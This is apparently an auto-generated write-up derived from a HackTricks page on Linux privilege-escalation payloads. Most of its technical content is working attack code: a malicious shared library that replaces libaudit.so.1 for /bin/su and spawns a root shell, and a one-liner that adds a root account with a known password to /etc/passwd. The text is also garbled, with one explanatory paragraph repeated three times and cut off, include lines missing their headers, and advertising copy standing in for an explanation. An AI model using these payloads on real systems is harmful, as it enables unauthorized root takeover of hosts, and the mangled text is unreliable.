# Payloads to execute

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E5147BB36F8D6B4`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/payloads-to-execute.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/payloads-to-execute.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Add user with password to _/etc/passwd_ Change password inside _/etc/shadow_ Add user to sudoers in _/etc/sudoers_ Abuse docker through the docker socket, usually in _/run/docker.sock_ or _/var/run/docker.sock_

## Concept

Add user with password to _/etc/passwd_ Change password inside _/etc/shadow_ Add user to sudoers in _/etc/sudoers_ Abuse docker through the docker socket, usually in _/run/docker.sock_ or _/var/run/docker.sock_

## Objective

Reproduce the documented solution for Payloads to execute and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Overwriting a library
- Overwriting a library (command 2)
- Overwriting a library (command 3)
- Add new root user to /etc/passwd

## Tools

objdump, file, openssl, docker

## Phases

### analysis: Overwriting a library

Check a library used by some binary, in this case /bin/su: In this case lets try to impersonate /lib/x86_64-linux-gnu/libaudit.so.1.\ So, check for functions of this library used by the su binary: The symbols audit_open, audit_log_acct_message, audit_log_acct_message and audit_fd are probably from the libaudit.so.1 library. As the libaudit.so.1 will be overwritten by the malicious shared library, these symbols should be present in the new shared library, otherwise the program will not be able to

```bash
ldd /bin/su
        linux-vdso.so.1 (0x00007ffef06e9000)
        libpam.so.0 => /lib/x86_64-linux-gnu/libpam.so.0 (0x00007fe473676000)
        libpam_misc.so.0 => /lib/x86_64-linux-gnu/libpam_misc.so.0 (0x00007fe473472000)
        libaudit.so.1 => /lib/x86_64-linux-gnu/libaudit.so.1 (0x00007fe473249000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fe472e58000)
        libdl.so.2 => /lib/x86_64-linux-gnu/libdl.so.2 (0x00007fe472c54000)
        libcap-ng.so.0 => /lib/x86_64-linux-gnu/libcap-ng.so.0 (0x00007fe472a4f000)
        /lib64/ld-linux-x86-64.so.2 (0x00007fe473a93000)
```

### analysis: Overwriting a library (command 2)

Check a library used by some binary, in this case /bin/su: In this case lets try to impersonate /lib/x86_64-linux-gnu/libaudit.so.1.\ So, check for functions of this library used by the su binary: The symbols audit_open, audit_log_acct_message, audit_log_acct_message and audit_fd are probably from the libaudit.so.1 library. As the libaudit.so.1 will be overwritten by the malicious shared library, these symbols should be present in the new shared library, otherwise the program will not be able to

```bash
objdump -T /bin/su | grep audit
0000000000000000      DF *UND*  0000000000000000              audit_open
0000000000000000      DF *UND*  0000000000000000              audit_log_user_message
0000000000000000      DF *UND*  0000000000000000              audit_log_acct_message
000000000020e968 g    DO .bss   0000000000000004  Base        audit_fd
```

### analysis: Overwriting a library (command 3)

Check a library used by some binary, in this case /bin/su: In this case lets try to impersonate /lib/x86_64-linux-gnu/libaudit.so.1.\ So, check for functions of this library used by the su binary: The symbols audit_open, audit_log_acct_message, audit_log_acct_message and audit_fd are probably from the libaudit.so.1 library. As the libaudit.so.1 will be overwritten by the malicious shared library, these symbols should be present in the new shared library, otherwise the program will not be able to

```c
#include
#include
#include

//gcc -shared -o /lib/x86_64-linux-gnu/libaudit.so.1 -fPIC inject.c

int audit_open;
int audit_log_acct_message;
int audit_log_user_message;
int audit_fd;

void inject()__attribute__((constructor));

void inject()
{
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
```

### analysis: Add new root user to /etc/passwd

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the official PEASS & HackTricks swag Join the 💬 Discord group or the telegram group or follow me on Twitter 🐦@carlospolopm. Share

```bash
echo hacker:$((mkpasswd -m SHA-512 myhackerpass || openssl passwd -1 -salt mysalt myhackerpass || echo '$1$mysalt$7DTZJIc9s6z60L6aj0Sui.') 2>/dev/null):0:0::/:/bin/bash >> /etc/passwd
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/payloads-to-execute.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/payloads-to-execute.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
